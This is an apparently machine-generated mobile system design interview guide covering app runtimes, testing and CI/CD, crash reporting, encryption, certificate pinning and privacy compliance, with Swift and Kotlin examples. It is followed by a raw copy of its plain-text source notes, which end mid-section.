        SwiftSrc["Swift Source"] --> LLVM["LLVM Compiler"] --> NativeCode["Native ARM64<br>Machine Code"]
    end
    subgraph And_RT ["Android Runtime - ART"]
        KotlinSrc["Kotlin Source"] --> DEX["DEX Bytecode"] --> ART_JIT["JIT Profiling<br>Hot paths identified"]
        ART_JIT --> AOT["AOT Compilation<br>dex2oat on idle/charging"]
        AOT --> OAT["OAT File<br>Optimized Native Code"]
    end

    classDef ios fill:#0f172a,color:#fff
    classDef android fill:#22c55e,color:#fff
    class SwiftSrc,LLVM,NativeCode ios
    class KotlinSrc,DEX,ART_JIT,AOT,OAT android
```

**Interview Talking Points:**

| Question | Answer |
|---|---|
| What is ART vs Dalvik? | Dalvik used JIT-only compilation; ART (Android 5.0+) combines AOT at install + JIT profiling at runtime for progressive optimization |
| How does Swift's dispatch differ from Objective-C? | Obj-C uses dynamic message dispatch (slow but flexible); Swift uses static dispatch by default (faster, inlinable). Use `@objc dynamic` to opt back into dynamic dispatch |
| What is whole-module optimization in Swift? | `SWIFT_COMPILATION_MODE = wholemodule` lets LLVM analyze all Swift files together, enabling cross-file inlining and dead code elimination for smaller, faster binaries |

---

## 3. Observability & Testing

### Overview
A robust testing strategy forms a pyramid: many fast unit tests at the base, fewer integration tests in the middle, and a small E2E suite at the top. Production observability (crash reporting, metrics, logging) closes the feedback loop between deployment and debugging.

### Testing Pyramid

```mermaid
flowchart TD
    E2E["E2E Tests<br>Detox / Appium<br>Full user journey — slowest"]
    UI_T["UI Tests<br>XCUITest / Espresso<br>Screen interactions"]
    INT["Integration Tests<br>Module boundaries<br>Real DB / stubbed network"]
    UNIT["Unit Tests<br>XCTest / JUnit<br>Isolated logic — fastest"]

    E2E --> UI_T --> INT --> UNIT

    classDef e2e  fill:#ef4444,color:#fff
    classDef ui   fill:#f59e0b,color:#fff
    classDef int  fill:#8b5cf6,color:#fff
    classDef unit fill:#22c55e,color:#fff
    class E2E e2e
    class UI_T ui
    class INT int
    class UNIT unit
```

---

### 3.1 Unit Testing

```swift
// iOS — XCTest
import XCTest
@testable import MyApp

final class LoginViewModelTests: XCTestCase {
    var sut: LoginViewModel!
    override func setUp() { sut = LoginViewModel(authService: MockAuthService()) }

    func test_loginEnabled_withValidCredentials() {
        sut.email = "test@example.com"; sut.password = "secret123"
        XCTAssertTrue(sut.isLoginEnabled)
    }

    func test_loginDisabled_withShortPassword() {
        sut.email = "test@example.com"; sut.password = "abc"
        XCTAssertFalse(sut.isLoginEnabled)
    }
}
```

```kotlin
// Android — JUnit + coroutines test
class LoginViewModelTest {
    @get:Rule val mainDispatcherRule = MainDispatcherRule()

    private val mockAuthService: AuthService = mockk()
    private lateinit var sut: LoginViewModel

    @Before fun setUp() { sut = LoginViewModel(mockAuthService) }

    @Test fun `login enabled with valid credentials`() {
        sut.email = "test@example.com"; sut.password = "secret123"
        assertTrue(sut.isLoginEnabled)
    }

    @Test fun `login disabled with short password`() {
        sut.email = "test@example.com"; sut.password = "abc"
        assertFalse(sut.isLoginEnabled)
    }
}
```

---

### 3.2 Mocking Frameworks

```swift
// iOS — protocol-based manual mock (Mockingbird for codegen)
protocol AuthService {
    func login(email: String, password: String) async throws -> AuthToken
}

final class MockAuthService: AuthService {
    var stubbedResult: Result<AuthToken, Error> = .failure(AuthError.unknown)
    var callCount = 0

    func login(email: String, password: String) async throws -> AuthToken {
        callCount += 1
        return try stubbedResult.get()
    }
}
```

```kotlin
// Android — MockK
@Test fun `login calls service with correct credentials`() = runTest {
    val mockService: AuthService = mockk()
    coEvery { mockService.login("a@b.com", "pass123") } returns AuthToken("token")

    LoginViewModel(mockService).login("a@b.com", "pass123")

    coVerify(exactly = 1) { mockService.login("a@b.com", "pass123") }
}
```

---

### 3.3 UI Testing

```swift
// iOS — XCUITest
final class LoginUITests: XCTestCase {
    let app = XCUIApplication()
    override func setUpWithError() throws {
        continueAfterFailure = false
        app.launch()
    }

    func test_loginFlow_navigatesToHome() {
        app.textFields["emailField"].tap()
        app.textFields["emailField"].typeText("user@example.com")
        app.secureTextFields["passwordField"].typeText("password123")
        app.buttons["loginButton"].tap()
        XCTAssertTrue(app.otherElements["homeScreen"].waitForExistence(timeout: 5))
    }
}
```

```kotlin
// Android — Espresso
@RunWith(AndroidJUnit4::class)
class LoginScreenTest {
    @get:Rule val activityRule = ActivityScenarioRule(LoginActivity::class.java)

    @Test fun loginFlow_displaysHome_onSuccess() {
        onView(withId(R.id.emailField))
            .perform(typeText("user@example.com"), closeSoftKeyboard())
        onView(withId(R.id.passwordField))
            .perform(typeText("password123"), closeSoftKeyboard())
        onView(withId(R.id.loginButton)).perform(click())
        onView(withId(R.id.homeScreen)).check(matches(isDisplayed()))
    }
}
```

---

### 3.4 CI/CD Pipeline

```mermaid
flowchart LR
    Push["Git Push"] --> CI["CI Runner<br>GitHub Actions /<br>Bitrise / Fastlane"]
    CI --> Build["Build<br>xcodebuild /<br>gradle assembleRelease"]
    Build --> Tests["Unit + UI Tests<br>Simulator / Emulator"]
    Tests -->|Pass| Sign["Code Signing<br>Provisioning / Keystore"]
    Sign --> Beta["Beta Distribution<br>TestFlight /<br>Play Internal Track"]
    Beta --> Rollout["Phased Rollout<br>1% → 10% → 100%"]
    Tests -->|Fail| Alert["Notify Team<br>Slack / Email"]

    classDef pass fill:#22c55e,color:#fff
    classDef fail fill:#ef4444,color:#fff
    classDef neutral fill:#1e40af,color:#fff
    class Sign,Beta,Rollout pass
    class Alert fail
    class Push,CI,Build,Tests neutral
```

---

### 3.5 E2E Testing

```javascript
// Detox (React Native or native)
describe('Login flow', () => {
  beforeAll(async () => { await device.launchApp(); });

  it('logs in with valid credentials', async () => {
    await element(by.id('emailField')).typeText('user@example.com');
    await element(by.id('passwordField')).typeText('password123');
    await element(by.id('loginButton')).tap();
    await expect(element(by.id('homeScreen'))).toBeVisible();
  });
});
```

---

### 3.6 Beta Distribution & Phased Rollouts

```mermaid
sequenceDiagram
    participant Dev as Developer
    participant CI as CI/CD Pipeline
    participant TF as TestFlight / Play Console
    participant Beta as Beta Users
    participant Prod as Production Users

    Dev->>CI: Push release tag
    CI->>CI: Build + sign
    CI->>TF: Upload build
    TF->>Beta: Distribute to testers
    Beta-->>Dev: Feedback / crash reports
    Dev->>TF: Promote to production
    TF->>Prod: Phased rollout 1%
    Note over TF,Prod: Monitor crash-free rate<br>Expand to 10% → 50% → 100%
```

---

### 3.7 Logging, Monitoring & Crash Reporting

```mermaid
flowchart TD
    Crash(["App Crash or ANR"]) --> SDK["Crashlytics / Sentry SDK"]
    SDK --> Report["Crash Report<br>Stack trace · Device · OS version<br>App version · User session breadcrumbs"]
    Report --> Sym["Symbolication<br>dSYM (iOS) / mapping.txt (Android)"]
    Sym --> Dash["Dashboard<br>Crash-free rate · Impact scope<br>Version comparison"]
    Dash --> Alert2["Alerting<br>Slack / PagerDuty"]
    Dash --> Debug["Developer Debug<br>Repro steps · Affected users"]

    classDef crash fill:#ef4444,color:#fff
    classDef proc  fill:#8b5cf6,color:#fff
    classDef out   fill:#22c55e,color:#fff
    class Crash crash
    class SDK,Report,Sym proc
    class Dash,Alert2,Debug out
```

**Interview Talking Points — Observability & Testing:**

| Question | Answer |
|---|---|
| What is the test pyramid and why does it matter for mobile? | Unit tests are fast and cheap; UI tests are slow and brittle on simulators/emulators. Inverting the pyramid leads to slow CI and fragile suites |
| How do you test coroutines? | Replace `Dispatchers.Main` with `TestCoroutineDispatcher` via a test rule; use `runTest` to execute coroutines synchronously under test |
| What is symbolication? | Maps crash addresses in stripped release builds back to source file + line number using dSYM (iOS) or ProGuard mapping.txt (Android) — critical for debugging production crashes |
| How do phased rollouts reduce risk? | Release to 1–5% of users first; if crash-free rate drops below threshold (e.g., 99.5%), halt before reaching all users |
| What is ANR in Android? | Application Not Responding — triggered when the main thread is blocked for >5 s (activity) or >10 s (broadcast). Detect with `StrictMode` in dev; visible in Play Console |
| What is EarlGrey 2.0? | Google's open-source iOS UI testing framework built on XCUITest; offers synchronization with app thread states, reducing flakiness compared to vanilla XCUITest |

---

## 4. Privacy & Security

### Overview
Privacy and security span four layers: **data in transit** (TLS), **data at rest** (encryption, secure storage), **runtime protection** (code integrity, obfuscation), and **regulatory compliance** (GDPR, CCPA). Defense-in-depth means all four layers must be addressed simultaneously.

### Security Layers

```mermaid
flowchart TD
    App(["Mobile App"]) --> Transit["In Transit<br>HTTPS / TLS 1.3<br>Certificate Pinning"]
    App --> AtRest["At Rest<br>Keychain / EncryptedSharedPreferences<br>Database encryption"]
    App --> Perm["Minimal Permissions<br>Least privilege<br>Contextual runtime requests"]
    App --> Code["Code Protection<br>R8 / ProGuard obfuscation<br>Code signing + App Attest"]
    App --> Comply["Compliance<br>GDPR · CCPA<br>App Store / Play policies"]

    classDef transit fill:#22c55e,color:#fff
    classDef storage fill:#1e40af,color:#fff
    classDef perm    fill:#8b5cf6,color:#fff
    classDef code    fill:#f59e0b,color:#fff
    classDef legal   fill:#ef4444,color:#fff
    class Transit transit
    class AtRest storage
    class Perm perm
    class Code code
    class Comply legal
```

---

### 4.1 Data Encryption — In Transit & At Rest

```swift
// iOS — CryptoKit AES-GCM (at rest)
import CryptoKit

struct EncryptionService {
    private let key = SymmetricKey(size: .bits256)

    func encrypt(_ data: Data) throws -> Data {
        try AES.GCM.seal(data, using: key).combined!
    }

    func decrypt(_ sealed: Data) throws -> Data {
        let box = try AES.GCM.SealedBox(combined: sealed)
        return try AES.GCM.open(box, using: key)
    }
}
```

```kotlin
// Android — AES-GCM with Android Keystore
object EncryptionService {
    private const val KEY_ALIAS = "app_master_key"
    private const val TRANSFORMATION = "AES/GCM/NoPadding"

    private fun getOrCreateKey(): SecretKey {
        val ks = java.security.KeyStore.getInstance("AndroidKeyStore").apply { load(null) }
        ks.getKey(KEY_ALIAS, null)?.let { return it as SecretKey }
        val spec = KeyGenParameterSpec.Builder(
            KEY_ALIAS, KeyProperties.PURPOSE_ENCRYPT or KeyProperties.PURPOSE_DECRYPT
        ).setBlockModes(KeyProperties.BLOCK_MODE_GCM)
         .setEncryptionPaddings(KeyProperties.ENCRYPTION_PADDING_NONE)
         .build()
        return KeyGenerator.getInstance(KeyProperties.KEY_ALGORITHM_AES, "AndroidKeyStore")
            .apply { init(spec) }.generateKey()
    }

    fun encrypt(data: ByteArray): Pair<ByteArray, ByteArray> {
        val cipher = Cipher.getInstance(TRANSFORMATION).apply { init(Cipher.ENCRYPT_MODE, getOrCreateKey()) }
        return Pair(cipher.doFinal(data), cipher.iv)
    }

    fun decrypt(data: ByteArray, iv: ByteArray): ByteArray {
        val cipher = Cipher.getInstance(TRANSFORMATION).apply {
            init(Cipher.DECRYPT_MODE, getOrCreateKey(), GCMParameterSpec(128, iv))
        }
        return cipher.doFinal(data)
    }
}
```

---

### 4.2 Certificate Pinning

```swift
// iOS — URLSession delegate for certificate pinning
class PinnedSessionDelegate: NSObject, URLSessionDelegate {
    private let pinnedKeyHash = "sha256/BASE64_ENCODED_PUBLIC_KEY_HASH=="

    func urlSession(
        _ session: URLSession,
        didReceive challenge: URLAuthenticationChallenge,
        completionHandler: @escaping (URLSession.AuthChallengeDisposition, URLCredential?) -> Void
    ) {
        guard let serverTrust = challenge.protectionSpace.serverTrust,
              let cert = SecTrustGetCertificateAtIndex(serverTrust, 0),
              publicKeyHash(for: cert) == pinnedKeyHash else {
            completionHandler(.cancelAuthenticationChallenge, nil)
            return
        }
        completionHandler(.useCredential, URLCredential(trust: serverTrust))
    }
}
```

```kotlin
// Android — OkHttp certificate pinning
val client = OkHttpClient.Builder()
    .certificatePinner(
        CertificatePinner.Builder()
            .add("api.example.com", "sha256/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=")
            .build()
    )
    .build()
```

---

### 4.3 Minimize Permission Usage

```swift
// iOS — request coarse location only
import CoreLocation

class LocationManager: NSObject, CLLocationManagerDelegate {
    private let manager = CLLocationManager()

    func requestApproximateLocation() {
        manager.delegate = self
        manager.desiredAccuracy = kCLLocationAccuracyKilometer
        manager.requestWhenInUseAuthorization()
        manager.requestLocation()
    }
}
```

```kotlin
// Android — contextual runtime permission
class LocationPermissionHandler(private val activity: ComponentActivity) {
    private val launcher = activity.registerForActivityResult(
        ActivityResultContracts.RequestPermission()
    ) { granted ->
        if (granted) startLocationUpdates() else showPermissionRationale()
    }

    fun requestCoarseLocation() {
        launcher.launch(Manifest.permission.ACCESS_COARSE_LOCATION)
    }
}
```

---

### 4.4 Code Security, Integrity & Obfuscation

```mermaid
flowchart TD
    Src["Source Code"] --> Compile["Compile"] --> Sign["Code Signing<br>iOS: Provisioning Profile<br>Android: Keystore"]
    Sign --> Obf["Obfuscation<br>Android: R8 / ProGuard<br>iOS: Bitcode + strip symbols"]
    Obf --> Attest["Runtime Integrity<br>iOS: App Attest<br>Android: Play Integrity API"]
    Attest --> Store["App Store /<br>Google Play"]

    classDef stage fill:#1e40af,color:#fff
    classDef check fill:#22c55e,color:#fff
    class Src,Compile stage
    class Sign,Obf,Attest,Store check
```

```kotlin
// Android — R8 in build.gradle (ProGuard rules)
// buildTypes { release { minifyEnabled true; shrinkResources true
//   proguardFiles getDefaultProguardFile('proguard-android-optimize.txt'), 'proguard-rules.pro' } }

// proguard-rules.pro — keep model classes used in JSON deserialization
// -keep class com.app.model.** { *; }
// -keepattributes Signature
```

---

### 4.5 Data Retention & Deletion

```kotlin
// Android — account deletion (GDPR right to erasure)
class AccountDeletionService(
    private val db: AppDatabase,
    private val prefs: SecurePreferences,
    private val api: ApiService
) {
    suspend fun deleteAccount(userId: String) {
        withContext(Dispatchers.IO) {
            api.requestAccountDeletion(userId)     // backend purge
            db.userDao().deleteAll()               // local DB
            prefs.clearToken()                     // secure prefs
            File(context.filesDir, userId).deleteRecursively() // files
        }
    }
}
```

---

### 4.6 Privacy Compliance

**Overview:** GDPR (EU), CCPA (California), and platform policies (App Store, Google Play) all impose requirements on data collection, consent, and user rights.

```mermaid
flowchart LR
    Collect["Collect Data"] --> Consent{"User Consent<br>Obtained?"}
    Consent -->|No| Block["Do Not Collect<br>Block feature"]
    Consent -->|Yes| Minimize["Collect Minimum<br>Required Data Only"]
    Minimize --> Store2["Store Encrypted<br>Retain Policy Applied"]
    Store2 --> Delete["User Requests Deletion<br>Right to Erasure"]
    Delete --> Purge["Purge: DB + Files<br>+ Backend + Backups"]

    classDef good fill:#22c55e,color:#fff
    classDef warn fill:#f59e0b,color:#fff
    classDef bad  fill:#ef4444,color:#fff
    class Minimize,Store2,Purge good
    class Consent warn
    class Block bad
```

**Interview Talking Points — Privacy & Security:**

| Question | Answer |
|---|---|
| What is certificate pinning and when to use it? | Ensures server cert/public key matches a known-good value, preventing MITM even if a CA is compromised. Use for high-value apps (banking, health) — but plan a key rotation strategy |
| GDPR vs CCPA — key differences? | GDPR covers all EU residents globally with strict consent + right to erasure; CCPA covers California residents with opt-out rights for data sale — less prescriptive on consent |
| What is App Attest / Play Integrity? | Hardware-backed attestation verifying the app is genuine, unmodified, and on a real device — used to protect sensitive API endpoints from emulator abuse |
| Why is R8 not a security mechanism? | Obfuscation makes reverse-engineering harder but not impossible; decompilers can rename symbols back. Security must come from server-side validation, not code secrecy |
| How do you implement right-to-erasure? | In-app delete flow → propagate to all backends → purge local DB, files, Keychain/EncryptedPrefs → confirm to user; document in privacy policy |

---

## 5. Cross-Cutting Themes

### Pattern Selection Guide

```mermaid
flowchart TD
    Need(["App Requirement"]) --> Q1{"Data type?"}
    Q1 -->|"Small settings<br>flags / prefs"| KV2["UserDefaults<br>Preferences DataStore"]
    Q1 -->|"Sensitive<br>tokens / keys"| SEC2["Keychain<br>EncryptedSharedPreferences"]
    Q1 -->|"Structured<br>relational"| DB2{"Query complexity?"}
    Q1 -->|"Large binary<br>media / docs"| FS2["File System<br>Documents / Internal"]

    SEC2 --> Q2{"Cross-device sync?"}
    Q2 -->|Yes| Sync["iCloud Keychain<br>Sync-enabled access group"]
    Q2 -->|No| Local2["Device-only<br>kSecAttrAccessibleWhenUnlocked"]

    DB2 -->|High| ORM2["Room / Core Data<br>Full ORM + migrations"]
    DB2 -->|Low| Fast["Realm / ObjectBox<br>Object-graph speed"]

    classDef decision fill:#8b5cf6,color:#fff
    classDef solution fill:#22c55e,color:#fff
    classDef caution  fill:#f59e0b,color:#fff
    class Q1,Q2,DB2 decision
    class KV2,FS2,ORM2,Fast,Sync,Local2 solution
    class SEC2 caution
```

---

### Common Interview Red Flags to Avoid

| Red Flag | Why It's Wrong | Correct Answer |
|---|---|---|
| "Store auth tokens in UserDefaults" | Plain-text file; readable from backups | Keychain (iOS) / EncryptedSharedPreferences (Android) with Keystore-backed key |
| "Run DB queries on the main thread" | Blocks UI; causes ANR / frozen frames | `Dispatchers.IO` + coroutines; Core Data background context |
| "Request all permissions at app launch" | Users deny upfront permission blasts | Request permissions contextually, just before the feature that needs them |
| "Retry in a tight loop" | Thundering herd — hammers a recovering service | Exponential backoff with jitter and a max attempt cap |
| "Disable ProGuard to fix crashes" | Leaves code exposed to reverse engineering | Fix the crash; add `-keep` rules for the specific class causing issues |
| "Ignore certificate errors in debug builds" | Debug flags can ship to production via misconfigured builds | Gate on `BuildConfig.DEBUG`; never disable validation unconditionally |
| "Put secrets in source code or BuildConfig" | Decompilable; visible with `strings` on the binary | Fetch secrets at runtime from a secure backend; use Android Keystore / iOS Keychain |
| "SharedPreferences for offline access tokens" | Readable without root on older Android devices | EncryptedSharedPreferences backed by Android Keystore |
| "SwiftUI everywhere in an existing UIKit app" | Interop overhead; SwiftUI lifecycle bugs in mixed contexts | Introduce SwiftUI screen by screen via `UIHostingController`; keep complex gesture/animation code in UIKit |
| "Store images in the database as BLOBs" | Bloats DB, degrades query performance | Store images on the file system; persist only the file path in the DB |

---

*Generated from `Description-mobile.txt` · ConceptToMD Agent v1.0 · July 2026*


---

<a id="document-015"></a>
## Source: `Description-Mobile.txt`

> Source content follows verbatim. The archived source is the canonical copy.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

Data Storage
Here are the details for various data storage options and performance optimization techniques in mobile system design.

---------------------------------------------------------------------------------------------------------

Key-Value Storage
    Key-value storage is ideal for storing small amounts of simple data like user settings and preferences. 
    It's not suitable for complex data structures or large datasets.
        - iOS: UserDefaults is the standard way to store small bits of user data. It's a simple key-value store 
        that persists across app launches.
        - Android: SharedPreferences is the traditional method for storing key-value pairs. Preferences DataStore 
        is a newer and more robust solution from Jetpack, which uses Kotlin Coroutines and Flow for asynchronous 
        data storage and provides better safety.

---------------------------------------------------------------------------------------------------------

Database
Databases are used for storing structured data that requires querying and relationships between different data points.
        - SQLite is a C-language library that implements a small, fast, self-contained, high-reliability, full-featured 
        SQL database engine. It's the most widely deployed database engine in the world.
        - Realm is an object database that provides a mobile-first, high-performance alternative to SQLite. It's 
        cross-platform and easy to use.
        - iOS: Core Data is Apple's object graph and persistence framework. It allows you to save, fetch, and manage 
        objects, and is built on top of SQLite by default.
        - Android: Room is a Jetpack persistence library that provides an abstraction layer over SQLite. It simplifies 
        database access and provides compile-time checks of SQL queries.
        - ObjectBox is another high-performance NoSQL database for mobile and IoT devices, known for its fast object 
        persistence and query capabilities.

---------------------------------------------------------------------------------------------------------

Secure Storage
For sensitive information like API tokens, passwords, and other credentials, it's crucial to use secure storage 
mechanisms provided by the OS.
    - iOS: "Keychain" is the secure storage solution on Apple platforms. It's a database that stores small pieces 
    of sensitive data in an encrypted container.
    - Android: EncryptedSharedPreferences and Jetpack Security are the recommended ways to store sensitive 
    key-value data securely. They use the Android KeyStore system to encrypt the data.

---------------------------------------------------------------------------------------------------------

File Storage
File storage is used for larger, unstructured data like images, audio, video, or large documents.
    - iOS provides directories like the Documents directory for user-generated content, the Library directory 
    for app-specific files, and the Caches directory for temporary data.
    - Android has similar options, including internal storage for app-private files and external storage 
    (shared storage) for files that can be accessed by other apps.

---------------------------------------------------------------------------------------------------------

Binary Storage
This is for storing data in a highly efficient, compact binary format.
    - Android: Proto DataStore is a Jetpack library that stores objects as protocol buffers, a language-agnostic, 
    fficient binary format. This is an excellent choice for storing type-safe, complex data structures.

---------------------------------------------------------------------------------------------------------

Performance & Optimization
Optimizing app performance is critical for a good user experience, battery life, and overall app health.
    a. Memory Management
        - Common Leak Sources: In iOS, common leaks often come from retain cycles in Swift (strong reference cycles) and 
        improper memory management in Objective-C. On Android, this can be due to holding a long-lived reference to a 
        Context or an Activity.
        - Leak Detection: Xcode's Instruments and Android Studio's Profiler are indispensable tools for detecting memory 
        leaks.
        - Profiling & Metrics: Regularly profiling your app helps you understand its memory usage, CPU load, and other 
        performance metrics to identify bottlenecks.

    b. CPU & Battery
        - Background Task Scheduling: Don't run intensive tasks in the background unnecessarily. Use system APIs 
        like WorkManager (Android) and BackgroundTasks (iOS) to schedule deferred work efficiently.
        - Power-Saving Modes:
            * iOS: App Nap is a feature that reduces the power consumption of background apps.
            * Android: Doze Mode is a deep sleep state that the device enters when it's stationary
            for a period, deferring most app activities to save battery.
        - Optimize Geo-Location Usage: Location services can be a huge battery drain. Use the lowest possible 
        accuracy and frequency settings you can get away with. Be mindful of when you need to be actively tracking 
        location versus just checking it periodically.

    c. Rendering & Animation
        - Smooth animations are key to a great user experience. A target of 60 frames per second (fps) is the goal. 
        Dropped frames (jank) can be caused by doing too much work on the main UI thread.
        - Android Studio's Layout Inspector and Xcode's View Debugger can help you identify overdrawing and complex 
        view hierarchies that slow down rendering.

    d. App Startup Time
        A slow app startup can frustrate users. Optimize the initialization process by deferring non-essential tasks 
        and loading only what is needed initially.

    e. App Size
        A large app size can deter users from downloading or updating. You should minimize the size of your app by:
        - Using image compression and asset catalog optimization.
        - Removing unused code and resources.
        - Using dynamic delivery features like App Bundles (Android) or on-demand resources (iOS) to download only what the user needs.







    ---------------------------------------------------------------------------------------------------------
========================================================================================================= 

UI Frameworks

---------------------------------------------------------------------------------------------------------
* Declarative
    
    Declarative frameworks let you describe what your UI should look like for a given state,
    and the framework automatically updates the UI when the state changes.
        - iOS: SwiftUI - A modern, declarative framework for building apps across all Apple platforms.
        - Android: Jetpack Compose - Android's modern toolkit for building native UI, offering a 
        declarative approach.

* Imperative
    
    Imperative frameworks require you to explicitly tell the system how to build and modify the UI 
    step-by-step.
    - iOS: UIKit - The traditional framework for building user interfaces on iOS.
    - Android: View System (XML / Code) - The original Android UI toolkit, where layouts are often defined
    in XML files and manipulated in code.

---------------------------------------------------------------------------------------------------------

* Lifecycle Management

    Lifecycle management refers to the series of states an app, or parts of an app, goes through from 
    launch to termination.
    
    iOS:
        - UIViewController, AppDelegate, SceneDelegate: These are the core components of the UIKit 
        lifecycle. The AppDelegate manages the app's overall lifecycle, while SceneDelegate handles 
        scene-based lifecycles (like multiple windows). UIViewController manages the lifecycle of individual 
        screens.
        - SwiftUI View: SwiftUI manages its own view lifecycle, primarily through its state management system.

    Android:
        - Activity, Fragment, Application: An Activity represents a single screen with a UI, a Fragment is a 
        reusable part of an activity, and the Application class represents the app's overall lifecycle.
        - Jetpack Compose: Compose views have their own composable lifecycle managed by the framework, handling 
        recomposition based on state changes.

---------------------------------------------------------------------------------------------------------

* Threading & Concurrency
Concurrency allows multiple tasks to make progress at the same time, preventing the UI from freezing.
    
    iOS:
        - GCD (Grand Central Dispatch): A low-level C API that provides a simple way to manage concurrent tasks.
        - Operation Queue: A higher-level abstraction built on top of GCD for more complex task management.
        - async/await, Tasks, Actors: Modern Swift concurrency features that provide a more structured and safe way 
        to handle asynchronous code. Actors are a new type that protects shared mutable state.

    Android:
        - Looper, Handler: The fundamental components for managing message queues and communication between threads.
        - ThreadPoolExecutor: A way to manage a pool of threads for executing multiple tasks concurrently.
        - Coroutines: A modern concurrency design pattern on Android that simplifies asynchronous programming with 
        lightweight threads.

---------------------------------------------------------------------------------------------------------

* Navigation
Navigation defines how a user moves between different screens or views in an app.

    iOS:
        - UINavigationController: The standard UIKit component for managing a stack of view controllers.
        - SwiftUI NavigationStack: The SwiftUI equivalent, managing a stack of views.

    Android:
        - Navigation Component: A Jetpack library that simplifies navigation between screens, providing 
        a consistent API and visual editor.
    
    Coordinator pattern: A design pattern used in iOS development to decouple navigation logic 
        from view controllers.
    
    Deep Links: URLs that link directly to specific content within a mobile app, rather than just the app's homepage.

---------------------------------------------------------------------------------------------------------

* Data Binding
Data binding is the process of synchronizing data between the UI and a data source.

    iOS:
        - Completion handlers: A common pattern for handling asynchronous results.
        - Combine: A framework for handling events over time, often used for reactive programming and data binding.
        - KVO (Key-Value Observing): An older mechanism in Objective-C/Cocoa to observe changes to properties.
        - ObservableObject: A protocol in SwiftUI that allows objects to publish changes to their properties, 
        triggering UI updates.

    Android:
        - LiveData: An observable data holder class that is lifecycle-aware, meaning it only updates UI components 
        when they're in an active state.
        - Kotlin Coroutines (Flow/StateFlow): Modern and flexible tools for handling streams of asynchronous data. 
        StateFlow is a specialized flow that represents a state and is excellent for data binding.

---------------------------------------------------------------------------------------------------------

* Runtime
The runtime is the environment in which an app's code is executed.
    
    - Android VM & Runtime: Android apps run on the Android Runtime (ART) which uses Ahead-of-Time (AOT) and 
        Just-in-Time (JIT) compilation to execute bytecode, providing performance benefits.
    - iOS Runtime: iOS apps are compiled to native machine code for the target processor. The Objective-C 
        runtime provides a dynamic environment, while Swift's runtime is more static but still supports 
        features like dynamic dispatch.

---------------------------------------------------------------------------------------------------------












---------------------------------------------------------------------------------------------------------
========================================================================================================= 

Observability & Testing
Here's a breakdown of the key concepts for observability and testing in mobile system design.

1. Unit Testing
    Unit testing involves testing individual, isolated components or "units" of your code to ensure they 
    work as expected.
        - iOS: `XCTest` is Apple's native testing framework, integrated directly into Xcode. It's the standard 
        for unit, integration, and performance testing on Apple platforms.
        - Android: `JUnit` is a popular framework for writing and running unit tests. It's a standard tool for 
        Java and Kotlin, and it's widely used in Android development.

2. Mocking Frameworks
    Mocking frameworks create mock objects that simulate the behavior of real objects, which is essential 
    for isolating the component being tested.
        - iOS: Mockingbird is a popular mocking framework for Swift, using a code generation approach.
        - Android: Mockito is the go-to mocking framework for Android. It allows you to create and configure mock 
        objects for testing.

3. Integration Testing
    Integration testing verifies that different modules or services in your app work together correctly. 
    This is done by testing the communication and data flow between them.

4. UI Testing
    UI testing automates user interactions to ensure the app's user interface functions as intended.
        - iOS: `XCUITest` is Apple's framework for UI testing, allowing you to write tests that simulate taps, 
        swipes, and other user actions. **EarlGrey 2.0** is an open-source framework from Google for UI testing 
        on iOS.
        - Android: `Espresso` is Google's primary UI testing framework for Android. It's designed to be fast and 
        reliable. **UI Automator** is a framework that allows you to test apps on a device, even those outside 
        of your own.

5. CI/CD
       CI/CD (Continuous Integration / Continuous Delivery)** is a set of practices that automates the building, 
       testing, and deployment of software. It helps teams ship code faster and with fewer bugs.

6. E2E Testing
    E2E (End-to-End) testing** simulates the full user journey through an application, from start to finish, 
    to ensure the entire system works correctly.
    - Detox and Appium are popular frameworks for cross-platform E2E testing. They allow you to write tests 
    that run on both iOS and Android.

7. Beta Distribution & Rollouts
    This phase involves distributing pre-release versions of the app to a limited audience for testing and feedback.
    - iOS: TestFlight** is Apple's service for distributing beta versions of apps.
    - Android: Google Play Console** provides tools for managing internal, closed, and open beta tests.
    - Phased rollouts** (or staged rollouts) are a strategy for releasing a new app version to a small 
    percentage of users first, and then gradually increasing the percentage over time. This helps to catch 
    major issues before they affect all users.

8. Logging & Monitoring
    Logging involves recording events and information about your app's behavior. **Monitoring** is the process 
    of collecting and analyzing this data to understand the app's health and performance. This data is critical 
    for debugging issues in production.

9. Metrics & Dashboards
    Metrics are quantifiable measures of your app's performance, such as crash-free users, network latency, and 
    app startup time. **Dashboards** are visual representations of these metrics, providing a centralized view of the 
    app's status and health.

10.Crash Reporting
    Crash reporting is the process of capturing and logging fatal errors in your app. Services like "Firebase Crashlytics"
    and "Sentry" automatically collect crash reports, providing valuable data to help developers debug and fix issues.




---------------------------------------------------------------------------------------------------------
========================================================================================================= 

Privacy & Security
Here are the details for key privacy and security considerations in mobile app development.

---------------------------------------------------------------------------------------------------------

a. Data Encryption
    Data encryption is the process of encoding data so that it cannot be understood by unauthorized parties.
    - In transit: Data should be encrypted using secure protocols like HTTPS (TLS/SSL) when being sent over 
    a network. This prevents man-in-the-middle attacks where an attacker could intercept and read data.
    - At rest: Data stored on the device should be encrypted to protect it from unauthorized access if the 
    device is lost or stolen. This applies to databases, files, and key-value stores.

b. Secure Storage
    Secure storage refers to using specific, OS-provided mechanisms to store sensitive data in an encrypted 
    and protected manner.
    - iOS: Keychain is the recommended way to store sensitive information like passwords, tokens, and cryptographic 
    keys. It is a secure, encrypted database managed by the OS.
    - Android: EncryptedSharedPreferences and the Android Keystore system are used to securely store small pieces 
    of data and cryptographic keys, respectively.

c. Minimize Data Collection
    To enhance user privacy, apps should only collect the data that is absolutely necessary for their functionality. 
    This minimizes the risk of a data breach and builds user trust. When collecting data, developers should be 
    transparent about what is being collected and why.

d. Minimize Permission Usage
    Apps should request only the permissions required to perform their core functions. For example, a weather app 
    shouldn't request access to the user's photos. This follows the principle of least privilege and reduces the 
    pp's attack surface.

e. Data Retention & Deletion
    Developers must establish clear policies for data retention, outlining how long user data will be stored. They 
    must also provide users with a straightforward way to delete their data from the app and associated servers. 
    This is a critical requirement for compliance with many privacy regulations.

f. Code Security, Integrity, Obfuscation
    - Code security involves writing code that is resilient to common vulnerabilities like injection attacks and 
    insecure data handling. This includes using a secure Software Development Lifecycle (SDLC) and conducting 
    code reviews.
    - Code integrity ensures that the code has not been tampered with. Techniques like code signing and checksums 
    verify that the app is genuine and unmodified.
    - Obfuscation is the process of making code difficult for humans to understand. This can help protect 
    intellectual property and make reverse engineering more challenging for potential attackers.

g. Privacy Compliance
